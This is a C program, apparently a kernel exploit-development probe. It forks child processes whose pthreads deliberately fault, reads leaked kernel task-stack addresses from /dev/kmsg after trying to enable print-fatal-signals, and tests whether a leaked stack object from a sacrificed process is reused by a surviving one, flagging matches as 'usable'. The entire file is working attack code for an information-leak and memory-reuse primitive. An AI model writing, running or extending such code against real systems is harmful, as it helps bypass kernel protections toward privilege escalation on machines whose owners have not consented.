/* If we leak a child's pthread stack, will OUR OWN next pthread get that object?
 *
 * This is the practical question: the leak must come from a process we can
 * sacrifice, but the attack runs in a process we must keep alive.  So the
 * reuse must happen ACROSS the fork boundary, from the sacrificed child's
 * pthread to the survivor's pthread.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>

static uint64_t read_stack_leak(int timeout_ms)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192];
    uint64_t found = 0;
    for (int i = 0; i < 400000 && timeout_ms > 0; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { usleep(1000); timeout_ms--; continue; } break; }
        b[n] = 0;
        char *p = strstr(b, "task.stack: ");
        if (p) found = strtoull(p + 12, NULL, 16);
    }
    close(fd);
    return found;
}

static void *fault_thread(void *a) { (void)a; volatile int *p = (volatile int *)0x12345000; *p = 1; return NULL; }

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int fd = open("/proc/sys/kernel/print-fatal-signals", O_WRONLY);
    if (fd >= 0) { write(fd, "1\n", 2); close(fd); }

    for (int r = 0; r < 8; r++) {
        /* 1. sacrificed child: one pthread, faults */
        pid_t c = fork();
        if (c == 0) {
            pthread_t t;
            pthread_create(&t, NULL, fault_thread, NULL);
            pthread_join(t, NULL);
            _exit(0);
        }
        uint64_t s_child = 0;
        for (int i = 0; i < 200 && !s_child; i++) { s_child = read_stack_leak(100); if (!s_child) usleep(20000); }
        int st; waitpid(c, &st, 0);

        /* 2. keep a survivor process, and inside it create one pthread that faults */
        pid_t s = fork();
        if (s == 0) {
            pthread_t t;
            pthread_create(&t, NULL, fault_thread, NULL);
            pthread_join(t, NULL);
            _exit(0);
        }
        uint64_t s_self = 0;
        for (int i = 0; i < 200 && !s_self; i++) { s_self = read_stack_leak(100); if (!s_self) usleep(20000); }
        waitpid(s, &st, 0);

        printf("[ir] %d: sacrificed=%#llx  survivor=%#llx  %s\n", r,
               (unsigned long long)s_child, (unsigned long long)s_self,
               s_child == s_self ? "<-- REUSED (usable!)" : "");
        fflush(stdout);
    }
    return 0;
}
